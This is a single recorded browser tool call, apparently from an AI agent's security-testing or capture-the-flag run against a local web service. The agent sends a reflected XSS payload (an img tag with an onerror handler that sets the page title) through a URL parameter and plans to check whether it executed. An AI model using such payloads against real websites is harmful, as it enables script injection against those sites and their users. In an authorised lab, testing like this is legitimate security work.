# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, eval returns before navigation completes, then check title in next call to confirm XSS execution via non-blocking payload","directly_call_identifier":"eval_navigate_xss_nonblock","directly_call_tool_name":"use_browser","directly_call_tool_params":{"js":"\u003c|TOOL_PARAM_js_oONM|\u003e\nlocation.href = \"http://127.0.0.1:32798/page?name=%3Cimg+src%3Dx+onerror%3Ddocument.title%3D%27XSS_EXEC%27\";\n\"navigating\"\n\u003c|TOOL_PARAM_js_END_oONM|\u003e","op":"eval","session":"ai-browser2"}}
```

